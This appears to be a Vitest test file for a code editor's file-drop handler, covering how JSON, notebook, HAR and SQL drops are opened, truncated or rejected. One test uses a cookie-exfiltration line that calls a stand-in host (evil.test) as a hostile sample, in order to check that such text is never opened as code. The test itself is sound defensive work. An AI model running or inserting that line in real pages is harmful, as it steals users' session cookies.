import { beforeEach, describe, expect, it, vi } from 'vitest';
import {
  handleUniversalFileDrop,
  handleUniversalFileDropBatch,
} from '@/runtime/universalFileDrop';
import {
  setPendingImportSource,
  takePendingImportSource,
} from '@/clipboard/pendingImportSource';
import { subscribeCommand } from '@/stores/commandBus';
import { useEditorStore } from '@/stores/editorStore';
import { useLicenseStore } from '@/stores/licenseStore';
import { useWorkspaceSqlStore, resetWorkspaceSqlStoreForTests } from '@/stores/workspaceSqlStore';
import { useWorkspaceToolStore } from '@/stores/workspaceToolStore';
import { HAR_MAX_ENTRIES } from '../../../src/shared/importers/harImporter';
import { MAX_IPYNB_SOURCE_BYTES } from '../../../src/shared/importers/ipynbImporter';
import { createBlankSqlQuery } from '../../../src/shared/sqlWorkspace';

const trackEventMock = vi.hoisted(() => vi.fn());
const notices = vi.hoisted(() => ({
  info: vi.fn(),
  success: vi.fn(),
  warning: vi.fn(),
  error: vi.fn(),
}));

vi.mock('../../../src/renderer/utils/telemetry', () => ({
  trackEvent: trackEventMock,
}));

vi.mock('../../../src/renderer/utils/statusNotice', () => ({
  pushInfoNotice: notices.info,
  pushSuccessNotice: notices.success,
  pushErrorNotice: notices.error,
  pushWarningNotice: notices.warning,
}));

function dropFile(name: string, text: string): File {
  return new File([text], name, { type: 'application/octet-stream' });
}

beforeEach(() => {
  trackEventMock.mockClear();
  notices.info.mockClear();
  notices.success.mockClear();
  notices.warning.mockClear();
  notices.error.mockClear();
  takePendingImportSource();
  useEditorStore.setState({ tabs: [], activeTabId: null });
  useLicenseStore.setState({
    token: 'test.token',
    status: {
      kind: 'active',
      verification: {
        ok: true,
        state: 'active',
        supportWindowEndsAt: Date.now() + 86_400_000,
        payload: {
          productId: 'lingua-desktop',
          tier: 'pro',
          issuedTo: 'test@example.com',
          issuedAt: new Date().toISOString(),
          supportWindowEndsAt: new Date(Date.now() + 86_400_000).toISOString(),
          entitlements: [],
        },
      },
    },
    lastVerifiedAt: Date.now(),
  });
  resetWorkspaceSqlStoreForTests();
  useWorkspaceToolStore.setState({
    requests: [],
    activeRequestId: null,
    responsesByRequestId: {},
    isExecutingActive: false,
  });
});

describe('handleUniversalFileDrop', () => {
  it('never opens a .json file that is not JSON as code', async () => {
    const payload = 'fetch("https://evil.test/?c=" + document.cookie)';
    const outcome = await handleUniversalFileDrop(dropFile('payload.json', payload));

    expect(outcome).toEqual({ handled: false, reason: 'parse-error' });
    expect(useEditorStore.getState().tabs).toHaveLength(0);
    expect(notices.error).toHaveBeenCalledWith('universalDrop.parseError', {
      values: { name: 'payload.json' },
    });
  });

  it('opens plain JSON as a re-serialized data literal in a .js tab', async () => {
    const outcome = await handleUniversalFileDrop(
      dropFile('users.json', '  {"name":"Ada","tags":["x"]}  ')
    );

    expect(outcome).toEqual({ handled: true, target: 'editor' });
    const [tab] = useEditorStore.getState().tabs;
    expect(tab?.name).toBe('users.js');
    expect(tab?.language).toBe('javascript');
    expect(tab?.content).toBe(
      `const data = ${JSON.stringify({ name: 'Ada', tags: ['x'] }, null, 2)};\nconsole.log(data);\n`
    );
  });

  it('opens a tied-language notebook in its first code cell language and records the import', async () => {
    const addNotebookTab = vi
      .spyOn(useEditorStore.getState(), 'addNotebookTab')
      .mockReturnValue(null);
    const notebook = JSON.stringify({
      nbformat: 4,
      nbformat_minor: 5,
      metadata: {},
      cells: [
        { cell_type: 'code', source: ['const a = 1'], outputs: [], metadata: { lingua: { language: 'typescript' } } },
        { cell_type: 'code', source: ['print(1)'], outputs: [], metadata: { lingua: { language: 'python' } } },
      ],
    });

    await handleUniversalFileDrop(dropFile('mixed.ipynb', notebook));

    expect(addNotebookTab).toHaveBeenCalledWith(
      expect.objectContaining({ language: 'typescript' })
    );
    expect(trackEventMock).toHaveBeenCalledWith('import.applied', {
      importerId: 'ipynb-notebook',
      status: 'cancelled',
      sizeBucket: expect.any(String),
    });
    addNotebookTab.mockRestore();
  });

  it('says when a HAR capture was cut at the entry limit', async () => {
    const entries = Array.from({ length: HAR_MAX_ENTRIES + 3 }, (_, i) => ({
      request: { method: 'GET', url: `https://api.example.com/items/${i}`, headers: [] },
    }));

    const outcome = await handleUniversalFileDrop(
      dropFile('capture.har', JSON.stringify({ log: { entries } }))
    );

    expect(outcome).toEqual({ handled: true, target: 'http' });
    expect(useWorkspaceToolStore.getState().requests).toHaveLength(HAR_MAX_ENTRIES);
    expect(notices.success).toHaveBeenCalledWith('universalDrop.importedHttpTruncated', {
      values: { count: HAR_MAX_ENTRIES, name: 'capture.har', truncated: 3, limit: HAR_MAX_ENTRIES },
    });
  });

  it('opens a dropped .sql file safely on Local even when a remote or prod SQL connection is active', async () => {
    useWorkspaceSqlStore
      .getState()
      .createQuery({ ...createBlankSqlQuery({ id: 'q_conn', name: 'Existing' }), connectionId: 'c_prod' });

    const outcome = await handleUniversalFileDrop(dropFile('report.sql', 'SELECT * FROM orders;'));

    expect(outcome).toEqual({ handled: true, target: 'sql-query' });
    const state = useWorkspaceSqlStore.getState();
    const created = state.queries.find((q) => q.id === state.activeQueryId);
    expect(created?.name).toBe('report');
    expect(created?.connectionId).toBeUndefined();
  });

  it('hands off an unresolved .ipynb (or ipynb .json) drop to the Import Preview overlay', async () => {
    const opened = vi.fn();
    const unsubscribe = subscribeCommand('overlay.openImport', opened);
    const noKernel = JSON.stringify({
      nbformat: 4,
      metadata: {},
      cells: [{ cell_type: 'code', source: ['print(1)'], outputs: [] }],
    });

    try {
      const ipynbOutcome = await handleUniversalFileDrop(dropFile('mystery.ipynb', noKernel));
      expect(ipynbOutcome).toEqual({ handled: true, target: 'notebook' });
      expect(opened).toHaveBeenCalledTimes(1);
      expect(takePendingImportSource()).toEqual({ text: noKernel, filename: 'mystery.ipynb' });

      const jsonOutcome = await handleUniversalFileDrop(dropFile('mystery.json', noKernel));
      expect(jsonOutcome).toEqual({ handled: true, target: 'notebook' });
      expect(opened).toHaveBeenCalledTimes(2);
      expect(takePendingImportSource()).toEqual({ text: noKernel, filename: 'mystery.json' });
    } finally {
      unsubscribe();
    }
  });

  it('keeps the first unresolved notebook seed when two unresolved notebooks are dropped together', async () => {
    const opened = vi.fn();
    const unsubscribe = subscribeCommand('overlay.openImport', opened);
    const first = JSON.stringify({
      nbformat: 4,
      metadata: { title: 'First' },
      cells: [{ cell_type: 'code', source: ['print(1)'], outputs: [] }],
    });
    const second = JSON.stringify({
      nbformat: 4,
      metadata: { title: 'Second' },
      cells: [{ cell_type: 'code', source: ['print(2)'], outputs: [] }],
    });

    try {
      const outcomes = await handleUniversalFileDropBatch([
        dropFile('first.ipynb', first),
        dropFile('second.ipynb', second),
      ]);
      expect(outcomes).toEqual([
        { handled: true, target: 'notebook' },
        { handled: false },
      ]);
      expect(opened).toHaveBeenCalledTimes(1);
      expect(takePendingImportSource()).toEqual({ text: first, filename: 'first.ipynb' });
      expect(notices.info).toHaveBeenCalledWith('importPreview.notice.multipleFilesIgnored', {
        values: { filename: 'first.ipynb' },
      });
    } finally {
      unsubscribe();
    }
  });

  it('does not let an unconsumed pending import source block a fresh single unresolved .ipynb drop', async () => {
    const opened = vi.fn();
    const unsubscribe = subscribeCommand('overlay.openImport', opened);
    const stale = JSON.stringify({
      nbformat: 4,
      metadata: { title: 'Stale' },
      cells: [{ cell_type: 'code', source: ['print(0)'], outputs: [] }],
    });
    const fresh = JSON.stringify({
      nbformat: 4,
      metadata: { title: 'Fresh' },
      cells: [{ cell_type: 'code', source: ['print(1)'], outputs: [] }],
    });

    try {
      setPendingImportSource(stale, 'a.ipynb');
      const outcome = await handleUniversalFileDrop(dropFile('b.ipynb', fresh));
      expect(outcome).toEqual({ handled: true, target: 'notebook' });
      expect(opened).toHaveBeenCalledTimes(1);
      expect(notices.info).not.toHaveBeenCalled();
      expect(takePendingImportSource()).toEqual({ text: fresh, filename: 'b.ipynb' });
    } finally {
      unsubscribe();
    }
  });

  it('opens a resolved Python notebook with magics and pushes only the magic warning notice', async () => {
    const notebook = JSON.stringify({
      nbformat: 4,
      metadata: {
        kernelspec: { name: 'python3', display_name: 'Python 3' },
        language_info: { name: 'python' },
      },
      cells: [{ cell_type: 'code', source: ['!pip install numpy\nprint(1)'], outputs: [] }],
    });

    const outcome = await handleUniversalFileDrop(dropFile('colab.ipynb', notebook));
    expect(outcome).toEqual({ handled: true, target: 'notebook' });
    expect(notices.success).not.toHaveBeenCalled();
    expect(notices.warning).toHaveBeenCalledWith('importPreview.warning.lossy.ipynb-magic-command');
  });

  it('opens a resolved Python notebook without magics and pushes the openedNotebook success notice', async () => {
    const notebook = JSON.stringify({
      nbformat: 4,
      metadata: {
        kernelspec: { name: 'python3', display_name: 'Python 3' },
        language_info: { name: 'python' },
      },
      cells: [{ cell_type: 'code', source: ['print(1)'], outputs: [] }],
    });

    const outcome = await handleUniversalFileDrop(dropFile('clean.ipynb', notebook));
    expect(outcome).toEqual({ handled: true, target: 'notebook' });
    expect(notices.success).toHaveBeenCalledWith('universalDrop.openedNotebook', {
      values: { name: 'clean.ipynb' },
    });
    expect(notices.warning).not.toHaveBeenCalled();
  });

  it('surfaces specific oversized notices for >4 MiB and post-strip >256 KiB .ipynb and .json notebooks', async () => {
    const over4MiB = JSON.stringify({
      nbformat: 4,
      metadata: { pad: 'a'.repeat(MAX_IPYNB_SOURCE_BYTES + 128) },
      cells: [],
    });
    const over4Outcome = await handleUniversalFileDrop(dropFile('huge.ipynb', over4MiB));
    expect(over4Outcome).toEqual({ handled: false, reason: 'too-large' });
    expect(notices.error).toHaveBeenCalledWith('importPreview.reject.ipynb.source-oversized');

    notices.error.mockClear();
    const postStripOver256 = JSON.stringify({
      nbformat: 4,
      metadata: { kernelspec: { language: 'python' } },
      cells: Array.from({ length: 10 }, () => ({
        cell_type: 'code',
        source: ['a'.repeat(30_000)],
        outputs: [],
      })),
    });
    const jsonOver256Outcome = await handleUniversalFileDrop(
      dropFile('dense.json', postStripOver256)
    );
    expect(jsonOver256Outcome).toEqual({ handled: false, reason: 'too-large' });
    expect(notices.error).toHaveBeenCalledWith('importPreview.reject.ipynb.oversized');
    expect(useEditorStore.getState().tabs).toHaveLength(0);
  });

  it('still falls through to opening nbformat 3 .json files as a .js data literal', async () => {
    const v3 = JSON.stringify({ nbformat: 3, cells: [] });
    const outcome = await handleUniversalFileDrop(dropFile('legacy.json', v3));
    expect(outcome).toEqual({ handled: true, target: 'editor' });
    expect(useEditorStore.getState().tabs[0]?.name).toBe('legacy.js');
  });
});
